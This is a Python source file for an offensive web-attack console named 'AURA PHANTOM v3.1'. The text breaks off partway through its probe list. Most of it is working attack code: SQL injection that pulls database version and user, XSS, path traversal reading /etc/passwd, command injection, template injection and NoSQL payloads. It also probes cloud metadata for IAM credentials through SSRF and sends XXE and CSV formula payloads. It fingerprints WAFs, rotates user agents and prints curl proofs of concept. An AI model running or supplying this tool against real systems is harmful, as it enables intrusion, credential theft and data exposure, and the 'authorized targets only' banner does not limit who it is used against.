#!/usr/bin/env python3
"""
╔════════════════════════════════════════════════════════════════════════╗
║  AURA PHANTOM v3.1 — offensive assessment console                      ║
║  108 probes · confidence tiers · poc per finding · diag mode           ║
║                                                                        ║
║  pip install requests                                                  ║
║  python3 phantom3.py --diag -u https://t.com                           ║
║                                                                        ║
║  AUTHORIZED TARGETS ONLY.                                              ║
╚════════════════════════════════════════════════════════════════════════╝
"""

import argparse, base64, hashlib, hmac, json, os, random, re, socket, ssl
import string, statistics, sys, threading, time
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urljoin, urlparse, quote, parse_qsl, urlencode
import requests

requests.packages.urllib3.disable_warnings()

# ═══════════════════════════ ui ═══════════════════════════
R="\033[0m"; B="\033[1m"; DIM="\033[2m"
RED="\033[91m"; YEL="\033[93m"; GRN="\033[92m"; CYN="\033[96m"; MAG="\033[95m"; GRY="\033[90m"
SEVC={"critical":RED,"high":YEL,"medium":MAG,"low":CYN,"info":GRY}
WEIGHT={"critical":25,"high":12,"medium":6,"low":2,"info":0}
MULT={"confirmed":1.0,"likely":0.7,"possible":0.35}

UAS=["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/122.0 Safari/537.36",
     "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/121.0 Safari/537.36",
     "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Version/17.3 Safari/605.1.15",
     "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148"]

G={"target":None,"findings":[],"notes":[],"creds":[],"report_dir":"phantom_reports",
   "budget":300,"budget_used":0,"hits":0}
_lk=threading.Lock()


def rnd(n=10,pool=string.ascii_lowercase+string.digits):
    return "".join(random.choices(pool,k=n))


def p(m,c=""):
    with _lk: print(c+m+R)


def add(sev,title,detail="",evidence="",fix="",conf="possible",poc=""):
    f={"sev":sev,"title":title,"detail":detail,"evidence":str(evidence)[:400],
       "fix":fix,"conf":conf,"poc":poc,"t":time.time()}
    with _lk:
        G["findings"].append(f); G["hits"]+=1
    mark={"confirmed":"✓","likely":"~","possible":"?"}[conf]
    p(f"  [{sev[:4].upper():<4}][{mark}] {title}",SEVC.get(sev,""))
    if detail: p(f"        {detail}",DIM)
    if poc: p(f"        {DIM}$ {poc}{R}")
    return f


def note(m):
    with _lk: G["notes"].append(m)
    p(f"  · {m}",GRY)


def budget_ok():
    return G["budget"]<=0 or G["budget_used"]<G["budget"]


# ═══════════════════════════ engine ═══════════════════════════

WAF_SIGS={"cloudflare":["cf-ray","cloudflare","__cf_bm"],
          "akamai":["akamai","ak-bmsc"],
          "imperva":["incapsula","visid_incap","imperva"],
          "awswaf":["awswaf","x-amzn-waf"],
          "f5":["bigip","x-wa-info"],
          "modsec":["mod_security","modsecurity","noyb"],
          "sucuri":["sucuri","x-sucuri"],
          "wordfence":["wordfence"]}

TRANSFORMS=[lambda s:s,
            lambda s:re.sub(r"[a-z]",lambda m:m.group(0).upper(),s),
            lambda s:"".join(c.upper() if i%2 else c for i,c in enumerate(s)),
            lambda s:re.sub(r"\s+","/**/",s),
            lambda s:quote(s,safe=""),
            lambda s:quote(quote(s,safe=""),safe=""),
            lambda s:re.sub(r"\s+","%09",s)]


class Engine:
    def __init__(self,delay=0.02,threads=12,sleep=2.0):
        self.s=requests.Session(); self.s.trust_env=False
        self.a=requests.adapters.HTTPAdapter(pool_connections=32,pool_maxsize=32,max_retries=0)
        self.s.mount("http://",self.a); self.s.mount("https://",self.a)
        self.delay=delay; self.threads=threads; self.sleep=sleep
        self.sem=threading.BoundedSemaphore(threads)
        self._next=0.0; self._t=threading.Lock()
        self.count=0; self.waf=None; self.soft=0; self.blocked=0
        self.base_ms=800; self.base_len=0

    def _acq(self):
        self.sem.acquire()
        with self._t:
            slot=max(time.time(),self._next); self._next=slot+self.delay
        w=slot-time.time()
        if w>0: time.sleep(w)

    def call(self,method,url,retry=1,**kw):
        h=dict(kw.pop("headers",{}))
        h.setdefault("User-Agent",random.choice(UAS))
        h.setdefault("Accept","text/html,application/xhtml+xml,*/*;q=0.8")
        h.setdefault("Accept-Language","en-US,en;q=0.9")
        last=None
        for att in range(retry+1):
            self._acq(); t0=time.time()
            try:
                r=self.s.request(method,url,headers=h,verify=False,timeout=(5,15),
                                 allow_redirects=False,stream=False,**kw)
                r.phantom_ms=int((time.time()-t0)*1000)
                with _lk: self.count+=1
                self._waf(r)
                return r
            except Exception as e:
                last=e
                if att<retry: time.sleep(0.25)
            finally:
                self.sem.release()
        note(f"FAIL {method} {url.split('?')[0][:58]} · {type(last).__name__}")
        raise last

    def _waf(self,r):
        blob=(json.dumps(dict(r.headers))+" "+r.text[:1200]).lower()
        for n,sigs in WAF_SIGS.items():
            if any(x in blob for x in sigs):
                if not self.waf:
                    self.waf=n; note(f"WAF: {n}")
                break
        if r.status_code in (403,429,503):
            self.blocked+=1
            if self.blocked==4:
                self.delay=min(self.delay*3+0.05,1.0)
                note(f"throttle on — delay {self.delay:.2f}s")
            elif self.blocked%8==0:
                self.delay=min(self.delay*1.6,1.5)
                note(f"still blocked ({self.blocked}) — delay {self.delay:.2f}s")

    def ms(self,method,url,**kw):
        try:
            r=self.call(method,url,**kw)
            return r.status_code,len(r.content),r.phantom_ms,r.text
        except Exception:
            return 0,0,99999,""

    def baseline(self,url):
        ls,ts=[],[]
        for _ in range(3):
            st,ln,ms,_=self.ms("GET",url+"?__p="+rnd(6))
            if st: ls.append(ln); ts.append(ms)
        self.base_len=int(statistics.median(ls)) if ls else 0
        self.base_ms=int(min(ts)) if ts else 800


E=Engine()


# ═══════════════════════════ detectors ═══════════════════════════

def d_regex(pat,flags=re.I):
    def f(r,pay,base):
        m=re.search(pat,r.text,flags)
        return bool(m),(m.group(0)[:110] if m else "")
    return f


def d_len(delta=45):
    def f(r,pay,base):
        d=abs(len(r.content)-len(base.content))
        return d>delta,f"len {len(base.content)}→{len(r.content)}"
    return f


def d_status(codes):
    def f(r,pay,base):
        return r.status_code in codes and r.status_code!=base.status_code,str(r.status_code)
    return f


def d_header(name):
    def f(r,pay,base):
        v=r.headers.get(name)
        return (v is not None and v!=base.headers.get(name)),f"{name}: {v}"
    return f


def d_anyin(*subs):
    def f(r,pay,base):
        low=r.text.lower()
        for s in subs:
            if s in low:
                i=low.find(s)
                return True,r.text[max(0,i-40):i+80]
        return False,""
    return f


# ═══════════════════════════ target ═══════════════════════════

def ask_target():
    u=input(f"{CYN}URL{R} > ").strip()
    if not u: return None
    if not u.startswith(("http://","https://")): u="https://"+u
    if not urlparse(u).hostname: p("bad url",RED); return None
    G["target"]=u; return u


FORM_SKIP={"submit","button","reset","_wpnonce","_token","csrf","csrf_token",
           "__RequestVerificationToken","authenticity_token"}


def send(rec,val,**kw):
    if rec["method"]=="POST":
        d=dict(rec["form"]); d[rec["name"]]=val
        kw["data"]=d; return "POST",rec["url"],kw
    pr=urlparse(rec["url"]); q=dict(parse_qsl(pr.query)); q[rec["name"]]=val
    return "GET",f"{pr.scheme}://{pr.netloc}{pr.path}?{urlencode(q)}",kw


def with_param(url,rec,val):
    return send(rec,val)[1]


def mine_params(url):
    out=[]; seen=set()
    pr=urlparse(url)
    try: html=E.call("GET",url).text
    except Exception: html=""

    def wake(n,action,method,form):
        if not n or n in seen or n.lower() in FORM_SKIP or len(n)>30: return
        seen.add(n)
        out.append({"name":n,"url":action,"method":method,"form":form})

    for k,_ in parse_qsl(pr.query): wake(k,url,"GET",{})

    for ft in re.findall(r"<form[^>]*>.*?</form>",html,re.S|re.I)[:8]:
        act=re.search(r'action=["\']([^"\']*)["\']',ft,re.I)
        meth="POST" if re.search(r'method=["\']?post',ft,re.I) else "GET"
        action=urljoin(url,act.group(1)) if act else url
        fields={}
        for nm,val in re.findall(
                r'<input[^>]*name=["\']([^"\']+)["\'][^>]*?value=["\']([^"\']*)["\']',ft,re.I):
            if nm.lower() not in FORM_SKIP: fields[nm]=val or "1"
        for nm in re.findall(r'<input[^>]*name=["\']([^"\']+)["\']',ft,re.I):
            fields.setdefault(nm,"1"); wake(nm,action,meth,fields)

    for s in re.findall(r'<script[^>]+src=["\']([^"\']+)["\']',html,re.I)[:4]:
        try: js=E.call("GET",urljoin(url,s)).text[:120000]
        except Exception: continue
        for q in re.findall(r'[?&]([A-Za-z_][\w\-]{1,28})=',js): wake(q,url,"GET",{})

    try:
        wb=requests.get(f"http://web.archive.org/cdx/search/cdx?url={pr.hostname}/*"
                        f"&output=json&fl=original&collapse=urlkey&limit=80",timeout=8).json()
        for row in wb[1:20]:
            if row:
                for k,_ in parse_qsl(urlparse(row[0]).query): wake(k,url,"GET",{})
    except Exception: pass

    for c in ("id","q","s","search","page","file","path","url","redirect","next",
              "view","name","cat","doc","img","ref","lang","p","slug","token","key"):
        if c not in seen: wake(c,url,"GET",{})
    return out[:30]


# ═══════════════════════════ deep attacks ═══════════════════════════

ERRDB=[("mysql",["you have an error in your sql syntax","mysql_fetch","check the manual"]),
       ("postgres",["postgresql","pg_query","unterminated quoted string"]),
       ("mssql",["microsoft sql native","odbc sql server","unclosed quotation mark"]),
       ("oracle",["ora-0","oracle error"]),
       ("sqlite",["sqlite","no such table"])]

TIME_SQLI={"mysql":("SLEEP({s})","SLEEP(0)"),"postgres":("pg_sleep({s})","pg_sleep(0)"),
           "mssql":("WAITFOR DELAY '0:0:{s}'","1"),
           "oracle":("dbms_pipe.receive_message(('a'),{s})","1")}

DBQ={"version":{"mysql":"@@version","postgres":"version()","mssql":"@@version",
                "oracle":"(SELECT banner FROM v$version WHERE rownum=1)"},
     "user":{"mysql":"current_user()","postgres":"current_user","mssql":"system_user"},
     "db":{"mysql":"database()","postgres":"current_database()","mssql":"db_name()"}}


def a_sqli(url,rec):
    for pay in ("'",'"',"')","';","1'","\\"):
        m,u,kw=send(rec,pay)
        try: r=E.call(m,u,**kw)
        except Exception: continue
        low=r.text.lower()
        for db,keys in ERRDB:
            for k in keys:
                if k in low and budget_ok():
                    i=low.find(k)
                    add("critical",f"SQLi error-based [{rec['name']}]",db,
                        r.text[max(0,i-90):i+130],"parameterized queries","confirmed",
                        f'curl "{url}" --data "{rec["name"]}={quote(pay)}"')
                    _sqli_confirm(url,rec,db)
                    return

    for db,(tr,_) in TIME_SQLI.items():
        for pay in ([f"1' ;{tr.format(s=E.sleep)}-- -"] if db=="mssql"
                    else [f"1' AND {tr.format(s=E.sleep)}-- -",f"1 AND {tr.format(s=E.sleep)}"]):
            gaps=[]
            for _ in range(2):
                m,u,kw=send(rec,pay)
                st,ln,ms,txt=E.ms(m,u,**kw)
                with _lk: G["budget_used"]+=1
                if st: gaps.append(ms)
            if len(gaps)==2 and min(gaps)>max(E.base_ms*2.5,E.sleep*700):
                add("critical",f"SQLi blind time [{rec['name']}]",
                    f"{db} {min(gaps)}ms","","parameterized queries","confirmed",pay)
                _sqli_confirm(url,rec,db)
                return

    m,u,kw=send(rec,f"{rnd(6)}' AND '1'='1")
    a=E.ms(m,u,**kw)
    m,u,kw=send(rec,f"{rnd(6)}' AND '1'='2")
    b=E.ms(m,u,**kw)
    if a[0] and b[0] and abs(len(a[3])-len(b[3]))>40:
        add("high",f"SQLi boolean [{rec['name']}]",
            f"{abs(len(a[3])-len(b[3]))}B diff","","parameterized","likely","")


def _sqli_confirm(url,rec,db):
    for lab in ("version","db","user"):
        q=DBQ.get(lab,{}).get(db)
        if not q: continue
        pay=f"-1' UNION SELECT {q},NULL,NULL-- -"
        m,u,kw=send(rec,pay)
        try: r=E.call(m,u,**kw)
        except Exception: continue
        for tok in ("mariadb","mysql","postgres","mssql","root@","admin@","www-data","Windows"):
            if tok in r.text.lower():
                i=r.text.lower().find(tok)
                add("high",f"DB {lab} leaked",r.text[max(0,i-40):i+90],"","least privilege","confirmed")
                break


def a_xss(url,rec):
    mk="pz"+rnd(6)
    m,u,kw=send(rec,mk+"<zq>")
    try: r=E.call(m,u,**kw)
    except Exception: return
    if mk not in r.text: return
    i=r.text.find(mk); left=r.text[max(0,i-150):i]
    if re.search(r"<script[^>]*>[^<]*$",left,re.I): ctx="script"
    elif re.search(r'["\']$',left): ctx="attr"
    elif re.search(r"href\s*=\s*[\"']?$",left,re.I): ctx="href"
    else: ctx="html"
    pays={"script":["';alert({m});//","</script><svg/onload=alert({m})>"],
          "attr":['" onfocus=alert({m}) autofocus="',"' onfocus=alert({m}) autofocus='"],
          "href":["javascript:alert({m})"],"html":["<svg/onload=alert({m})>","<img src=x onerror=alert({m})>"]}[ctx]
    for tp in pays:
        pay=tp.format(m=rnd(5))
        m2,u2,kw2=send(rec,pay)
        try: rr=E.call(m2,u2,**kw2)
        except Exception: continue
        if pay in rr.text:
            add("high",f"XSS {ctx} [{rec['name']}]",pay,"","output encoding + CSP","confirmed",
                f'curl "{with_param(url,rec,pay)}"')
            return
    add("medium",f"XSS reflect {ctx} [{rec['name']}]",mk,"","encode + CSP","likely")


def a_lfi(url,rec):
    for pay in ["../"*i+"etc/passwd" for i in range(2,8)]+[
            "....//....//....//etc/passwd","/etc/passwd","%2e%2e%2f%2e%2e%2fetc/passwd",
            "..%252f..%252fetc%252fpasswd","php://filter/convert.base64-encode/resource=index.php",
            "/proc/self/environ","../../../../windows/win.ini"]:
        m,u,kw=send(rec,pay)
        try: r=E.call(m,u,**kw)
        except Exception: continue
        if "root:x:0:0" in r.text:
            sh=[l for l in r.text.splitlines() if ":/bin/" in l][:4]
            add("critical",f"LFI [{rec['name']}]",pay,"\n".join(sh),"realpath allowlist","confirmed",
                f'curl "{with_param(url,rec,pay)}"')
            return
        if "[extensions]" in r.text:
            add("critical",f"LFI windows [{rec['name']}]",pay,"","realpath","confirmed"); return
        if "PATH=" in r.text and r.status_code==200:
            add("high",f"LFI environ [{rec['name']}]",pay,"","disable","confirmed"); return
        if pay.startswith("php://") and len(r.text)>300:
            add("high",f"LFI php filter [{rec['name']}]",pay,"","disable wrapper","likely"); return


def a_cmdi(url,rec):
    for pay in [";sleep {s};","|sleep {s}|","$(sleep {s})","`sleep {s}`","%0asleep {s}","&&sleep {s}"]:
        pay=pay.format(s=E.sleep)
        m,u,kw=send(rec,pay)
        st,ln,ms,txt=E.ms(m,u,**kw)
        if st and ms>max(E.base_ms*2.2,2000):
            add("critical",f"command injection [{rec['name']}]",f"{ms}ms","","no shell","confirmed",
                f'curl "{with_param(url,rec,pay)}"')
            return
    for pay in (";id;","|id|","$(id)"):
        m,u,kw=send(rec,pay)
        try: r=E.call(m,u,**kw)
        except Exception: continue
        mm=re.search(r"uid=\d+\([^)]*\)",r.text)
        if mm:
            add("critical",f"command output [{rec['name']}]",mm.group(0),"","escape","confirmed"); return


def a_ssti(url,rec):
    for pay in ("{{7*7}}","${7*7}","#{7*7}","@(7*7)","{{7*'7'}}"):
        m,u,kw=send(rec,pay)
        try: r=E.call(m,u,**kw)
        except Exception: continue
        if "49" in r.text and pay not in r.text:
            add("high",f"SSTI [{rec['name']}]",pay,"","sandbox","confirmed",
                f'curl "{with_param(url,rec,pay)}"')
            return
        if "7777777" in r.text:
            add("high",f"SSTI confirmed [{rec['name']}]",pay,"","sandbox","confirmed"); return


def a_ssrf(url,rec):
    for nm,tgt,keys in [("aws","http://169.254.169.254/latest/meta-data/",["ami-id","instance-id"]),
                        ("aws-iam","http://169.254.169.254/latest/meta-data/iam/security-credentials/",["AccessKeyId"]),
                        ("gcp","http://metadata.google.internal/computeMetadata/v1/",["computeMetadata"]),
                        ("azure","http://169.254.169.254/metadata/instance?api-version=2021-02-01",["vmId"]),
                        ("file","file:///etc/passwd",["root:x:0:0"]),
                        ("redis","gopher://127.0.0.1:6379/_INFO",["redis_version"])]:
        m,u,kw=send(rec,tgt)
        try: r=E.call(m,u,**kw)
        except Exception: continue
        if any(k in r.text for k in keys):
            add("critical",f"SSRF {nm} [{rec['name']}]",r.text[:150],"","egress allowlist","confirmed",
                f'curl "{with_param(url,rec,quote(tgt))}"')
            return
    mz,uz,kwz=send(rec,"http://127.0.0.1:1/")
    _,dead,_,_=E.ms(mz,uz,**kwz)
    if not dead: return
    def probe(pt):
        m,u,kw=send(rec,f"http://127.0.0.1:{pt}/")
        st,ln,ms,_=E.ms(m,u,**kw)
        if st and st<500 and ln>60 and abs(ln-dead)>25:
            add("high",f"SSRF internal :{pt}",f"{ln}B","","egress ACL","likely")
    with ThreadPoolExecutor(6) as ex: list(ex.map(probe,[22,80,443,3306,5432,6379,9200]))


def a_nosql(url,rec):
    m0,u0,kw0=send(rec,rnd(9))
    try: base=E.call(m0,u0,**kw0)
    except Exception: return
    for pay in ("[$ne]=x","[$gt]=","[$regex]=^a","[$exists]=1",'{"$ne":null}'):
        m,u,kw=send(rec,pay)
        try: r=E.call(m,u,**kw)
        except Exception: continue
        if r.status_code==200 and abs(len(r.text)-len(base.text))>200:
            add("high",f"NoSQL injection [{rec['name']}]",pay,"","type cast","likely",
                f'curl "{with_param(url,rec,quote(pay))}"')
            return


def _redirect(url,rec):
    for pay in ("//evil-phantom.test","https://evil-phantom.test","/\\evil-phantom.test","///evil-phantom.test"):
        m,u,kw=send(rec,pay)
        try: r=E.call(m,u,**kw)
        except Exception: continue
        loc=r.headers.get("Location","")
        if "evil-phantom.test" in loc:
            add("medium",f"open redirect [{rec['name']}]",f"{pay} → {loc}","","allowlist","confirmed",
                f'curl -i "{with_param(url,rec,quote(pay))}"')
            return


# ═══════════════════════════ signature registry ═══════════════════════════

MAGIC=rnd(8)

ATK=[
 {"n":"SQLi deep (error/union/blind)","c":"inject","k":"param","s":"critical","f":"parameterized queries","fn":a_sqli},
 {"n":"XSS context-aware","c":"inject","k":"param","s":"high","f":"output encoding","fn":a_xss},
 {"n":"LFI / path traversal","c":"inject","k":"param","s":"critical","f":"realpath allowlist","fn":a_lfi},
 {"n":"Command injection (blind)","c":"inject","k":"param","s":"critical","f":"no shell","fn":a_cmdi},
 {"n":"SSTI engine probe","c":"inject","k":"param","s":"high","f":"sandbox","fn":a_ssti},
 {"n":"SSRF + internal ports","c":"inject","k":"param","s":"critical","f":"egress allowlist","fn":a_ssrf},
 {"n":"NoSQL operator injection","c":"inject","k":"param","s":"high","f":"type cast","fn":a_nosql},
 {"n":"Open redirect","c":"inject","k":"param","s":"medium","f":"allowlist","fn":_redirect},

 {"n":"LDAP injection","c":"inject","k":"param","s":"high","f":"escape special chars",
  "det":d_anyin("ldaperror","javax.naming","invalid dn"),"pays":["*)(uid=*","*))%00","admin*",")(|(uid=*)"]},
 {"n":"XPath injection","c":"inject","k":"param","s":"medium","f":"param binding",
  "det":d_anyin("xpath","xpathexception"),"pays":["' or '1'='1","x' or name()='x","'] | //* | a['"]},
 {"n":"CRLF / header injection","c":"inject","k":"param","s":"high","f":"strip CRLF",
  "det":d_header("phantom-split"),"pays":[f"{MAGIC}%0d%0aPhantom-Split:1"]},
 {"n":"Email header injection","c":"inject","k":"param","s":"medium","f":"sanitize",
  "det":d_anyin("bcc","%0a"),"pays":["a@b.com%0aBcc:evil@phantom.test"]},
 {"n":"Template engine error probe","c":"inject","k":"param","s":"low","f":"sandbox",
  "det":d_anyin("templateerror","jinja2","twig","freemarker"),"pays":["{{","${","#{","<%"]},
 {"n":"SSI injection","c":"inject","k":"param","s":"medium","f":"disable SSI",
  "det":d_anyin("date_local","echo var"),"pays":['<!--#echo var="DATE_LOCAL" -->']},
 {"n":"ESI injection","c":"inject","k":"param","s":"medium","f":"validate ESI",
  "det":d_anyin("esi:include","esi:vars"),"pays":['<esi:include src="/x"/>']},
 {"n":"CRLF in path","c":"inject","k":"url","s":"high","f":"strip CRLF","det":d_header("phantom-h"),"pays":["a%0d%0aPhantom-H:1"]},
 {"n":"Hyperlink injection (path)","c":"inject","k":"url","s":"low","f":"normalize","det":d_anyin("evil-phantom"),"pays":["https://evil-phantom.test"]},
 {"n":"JSON injection in param","c":"inject","k":"param","s":"medium","f":"type validation",
  "det":d_anyin("phantomjson"),"pays":['{"a":"phantomjson"}','[1,2]']},
 {"n":"Prototype pollution","c":"inject","k":"param","s":"medium","f":"freeze prototype",
  "det":d_anyin("__proto__","constructor"),"pays":["__proto__[x]=1","constructor[prototype][x]=1"]},
 {"n":"XXE in param","c":"inject","k":"param","s":"high","f":"disable DTD",
  "det":d_anyin("root:x:0:0"),"pays":['<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>']},
 {"n":"CSV injection surface","c":"inject","k":"param","s":"low","f":"prefix formula",
  "det":d_anyin("=cmd","@sum"),"pays":["=cmd|' /C calc'!A0","+1+1"]},

 {"n":"HTTP method override","c":"api","k":"url","s":"medium","f":"honor override only if needed","det":d_status({200}),"pays":[]},
 {"n":"GraphQL introspection","c":"api","k":"url","s":"medium","f":"disable in prod","fn":None},
 {"n":"BOLA / IDOR numeric","c":"api","k":"param","s":"high","f":"object-level authz","det":d_len(150),"pays":["1","2","0","999999"]},
 {"n":"Mass assignment","c":"api","k":"param","s":"medium","f":"whitelist fields",
  "det":d_anyin("is_admin","role","verified"),"pays":["is_admin=1","role=admin","verified=true"]},
 {"n":"Auth bypass — path trick","c":"api","k":"url","s":"high","f":"canonicalize","det":d_status({200}),"pays":[]},
 {"n":"Auth bypass — case toggle","c":"api","k":"url","s":"medium","f":"case-insensitive rules","det":d_status({200}),"pays":[]},
 {"n":"Auth bypass — trailing dot/semicolon","c":"api","k":"url","s":"medium","f":"normalize path","det":d_status({200}),"pays":[]},
 {"n":"Broken object property authz","c":"api","k":"param","s":"medium","f":"field filter",
  "det":d_anyin("password","email","token"),"pays":["password","email","token","api_key"]},
 {"n":"Price / quantity tamper","c":"api","k":"param","s":"medium","f":"server-side calc","det":d_len(60),"pays":["-1","0","0.01"]},

 {"n":"Upload — extension bypass","c":"upload","k":"url","s":"high","f":"validate content+ext","det":d_anyin(".php",".jsp"),"pays":[]},
 {"n":"Upload — double extension","c":"upload","k":"url","s":"medium","f":"rename on server","det":d_anyin("shell.php"),"pays":[]},
 {"n":"Upload — content-type spoof","c":"upload","k":"url","s":"medium","f":"magic-byte check","det":d_anyin("multipart"),"pays":[]},

 {"n":"JWT attack (none/weak/kid)","c":"auth","k":"url","s":"critical","f":"strong secret + alg allowlist","fn":None},
 {"n":"Session fixation","c":"auth","k":"url","s":"medium","f":"rotate on login","det":d_anyin("set-cookie"),"pays":[]},
 {"n":"Cookie flags missing","c":"auth","k":"url","s":"medium","f":"Secure+HttpOnly+SameSite","det":d_anyin("set-cookie"),"pays":[]},
 {"n":"Cookie scope too wide","c":"auth","k":"url","s":"low","f":"narrow domain/path","det":d_anyin("domain="),"pays":[]},
 {"n":"Default credentials","c":"auth","k":"url","s":"critical","f":"force change","fn":None},
 {"n":"Password policy weak","c":"auth","k":"url","s":"low","f":"min length 12","det":d_anyin("weak","short"),"pays":[]},
 {"n":"Account enum via login","c":"auth","k":"url","s":"low","f":"generic errors","det":d_anyin("not found","incorrect"),"pays":[]},
 {"n":"OAuth redirect_uri wildcard","c":"auth","k":"param","s":"high","f":"exact match",
  "det":d_anyin("redirect_uri"),"pays":["https://evil-phantom.test"]},
 {"n":"OAuth state missing","c":"auth","k":"url","s":"medium","f":"require state","det":d_anyin("state="),"pays":[]},
 {"n":"Logout CSRF","c":"auth","k":"url","s":"low","f":"token on logout","det":d_anyin("logout"),"pays":[]},
 {"n":"Remember-me token weak","c":"auth","k":"url","s":"medium","f":"signed + rotated","det":d_anyin("remember"),"pays":[]},

 {"n":"Security headers missing","c":"config","k":"url","s":"medium","f":"add CSP/HSTS/XFO","fn":None},
 {"n":"CSP weak directives","c":"config","k":"url","s":"medium","f":"no unsafe-inline",
  "det":d_anyin("unsafe-inline","unsafe-eval"),"pays":[]},
 {"n":"Clickjacking (frame)","c":"config","k":"url","s":"medium","f":"frame-ancestors","det":d_anyin("x-frame-options","frame-ancestors"),"pays":[]},
 {"n":"HSTS missing","c":"config","k":"url","s":"medium","f":"HSTS max-age","det":d_anyin("strict-transport"),"pays":[]},
 {"n":"TLS version weak","c":"config","k":"url","s":"high","f":"TLS1.2+","fn":None},
 {"n":"TLS cert invalid","c":"config","k":"url","s":"high","f":"valid chain","fn":None},
 {"n":"Dangerous HTTP methods","c":"config","k":"url","s":"medium","f":"disable PUT/DELETE/TRACE",
  "det":d_anyin("put","delete","trace"),"pays":[]},
 {"n":"TRACE enabled (XST)","c":"config","k":"url","s":"low","f":"TraceEnable off","det":d_anyin("trace /"),"pays":[]},
 {"n":"CORS wildcard + creds","c":"config","k":"url","s":"high","f":"allowlist","fn":None},
 {"n":"CORS origin reflect","c":"config","k":"url","s":"medium","f":"allowlist","det":d_anyin("evil-phantom"),"pays":[]},
 {"n":"Host header reflection","c":"config","k":"url","s":"medium","f":"absolute URLs","det":d_anyin("evil-phantom"),"pays":[]},
 {"n":"X-Forwarded-Host trust","c":"config","k":"url","s":"medium","f":"whitelist","det":d_anyin("evil-phantom"),"pays":[]},
 {"n":"X-Original-URL override","c":"config","k":"url","s":"medium","f":"strip at edge","det":d_status({200}),"pays":[]},
 {"n":"Rate limit absent","c":"config","k":"url","s":"medium","f":"limit_req/fail2ban","fn":None},
 {"n":"Cache-control on auth pages","c":"config","k":"url","s":"medium","f":"no-store","det":d_anyin("no-store","private"),"pays":[]},
 {"n":"Mixed content","c":"config","k":"url","s":"low","f":"relative/all-HTTPS",
  "det":d_regex(r'(?:src|href)=["\']http://'),"pays":[]},
 {"n":"SRI missing on scripts","c":"config","k":"url","s":"low","f":"integrity attr","det":d_anyin("integrity="),"pays":[]},
 {"n":"COOP/COEP missing","c":"config","k":"url","s":"low","f":"add COOP/COEP","det":d_anyin("cross-origin-opener"),"pays":[]},
 {"n":"Referrer-Policy missing","c":"config","k":"url","s":"low","f":"no-referrer","det":d_anyin("referrer-policy"),"pays":[]},
 {"n":"Permissions-Policy missing","c":"config","k":"url","s":"low","f":"restrict features","det":d_anyin("permissions-policy"),"pays":[]},
 {"n":"Server banner leak","c":"config","k":"url","s":"low","f":"disable banner","det":d_header("server"),"pays":[]},
 {"n":"Directory listing","c":"config","k":"url","s":"medium","f":"autoindex off","det":d_anyin("index of /"),"pays":[]},
 {"n":"WAF present","c":"config","k":"url","s":"info","f":"keep tuned","det":d_anyin("cf-ray","incapsula","akamai"),"pays":[]},

 {"n":".env exposed","c":"exposed","k":"url","s":"critical","f":"block / relocate","det":d_anyin("app_key","db_password","app_secret"),"pays":[]},
 {"n":".env variants","c":"exposed","k":"url","s":"high","f":"block all","det":d_anyin("db_host"),"pays":[]},
 {"n":".git exposed","c":"exposed","k":"url","s":"critical","f":"deny .git","det":d_anyin("[core]","refs/"),"pays":[]},
 {"n":".svn exposed","c":"exposed","k":"url","s":"medium","f":"deny .svn","det":d_anyin("svn"),"pays":[]},
 {"n":".hg exposed","c":"exposed","k":"url","s":"medium","f":"deny .hg","det":d_anyin("[paths]"),"pays":[]},
 {"n":".bzr exposed","c":"exposed","k":"url","s":"low","f":"deny .bzr","det":d_anyin("bzr"),"pays":[]},
 {"n":"SQL dump exposed","c":"exposed","k":"url","s":"critical","f":"move out of webroot","det":d_anyin("insert into","create table"),"pays":[]},
 {"n":"Backup archive exposed","c":"exposed","k":"url","s":"high","f":"move out","det":d_anyin("pax_global_header","backup"),"pays":[]},
 {"n":"Config file exposed","c":"exposed","k":"url","s":"high","f":"block","det":d_anyin("app_name","secret"),"pays":[]},
 {"n":"phpinfo exposed","c":"exposed","k":"url","s":"medium","f":"restrict","det":d_anyin("php version"),"pays":[]},
 {"n":"Apache server-status","c":"exposed","k":"url","s":"medium","f":"allowlist","det":d_anyin("apache server status"),"pays":[]},
 {"n":"Spring actuator","c":"exposed","k":"url","s":"high","f":"secure actuator","det":d_anyin("propertysources","beans"),"pays":[]},
 {"n":"Actuator env leak","c":"exposed","k":"url","s":"critical","f":"secure","det":d_anyin("systemproperties","systemenvironment"),"pays":[]},
 {"n":"Swagger / OpenAPI","c":"exposed","k":"url","s":"medium","f":"gate in prod","det":d_anyin("swagger","openapi"),"pays":[]},
 {"n":"GraphQL IDE exposed","c":"exposed","k":"url","s":"medium","f":"disable playground","det":d_anyin("graphiql","playground"),"pays":[]},
 {"n":"Tomcat manager","c":"exposed","k":"url","s":"high","f":"restrict + strong creds","det":d_anyin("tomcat"),"pays":[]},
 {"n":"Jenkins script console","c":"exposed","k":"url","s":"high","f":"secure","det":d_anyin("jenkins"),"pays":[]},
 {"n":"Grafana exposed","c":"exposed","k":"url","s":"medium","f":"gate","det":d_anyin("grafana"),"pays":[]},
 {"n":"Kibana exposed","c":"exposed","k":"url","s":"medium","f":"gate","det":d_anyin("kibana"),"pays":[]},
 {"n":"Elasticsearch public","c":"exposed","k":"url","s":"critical","f":"auth + bind","det":d_anyin("you know, for search"),"pays":[]},
 {"n":"Redis public","c":"exposed","k":"url","s":"critical","f":"bind + auth","det":d_anyin("redis_version"),"pays":[]},
 {"n":"phpMyAdmin exposed","c":"exposed","k":"url","s":"high","f":"gate","det":d_anyin("phpmyadmin"),"pays":[]},
 {"n":"Docker API public","c":"exposed","k":"url","s":"critical","f":"TLS + auth","det":d_anyin("containers/json","docker"),"pays":[]},
 {"n":"Kubernetes API public","c":"exposed","k":"url","s":"critical","f":"RBAC + auth","det":d_anyin("kubeconfig","apiversion"),"pays":[]},
 {"n":"security.txt","c":"exposed","k":"url","s":"info","f":"add contact","det":d_anyin("contact:"),"pays":[]},
 {"n":"robots.txt disclosure","c":"exposed","k":"url","s":"low","f":"only real secrets hidden","det":d_anyin("disallow:"),"pays":[]},
 {"n":"sitemap disclosure","c":"exposed","k":"url","s":"info","f":"ok","det":d_anyin("<urlset"),"pays":[]},
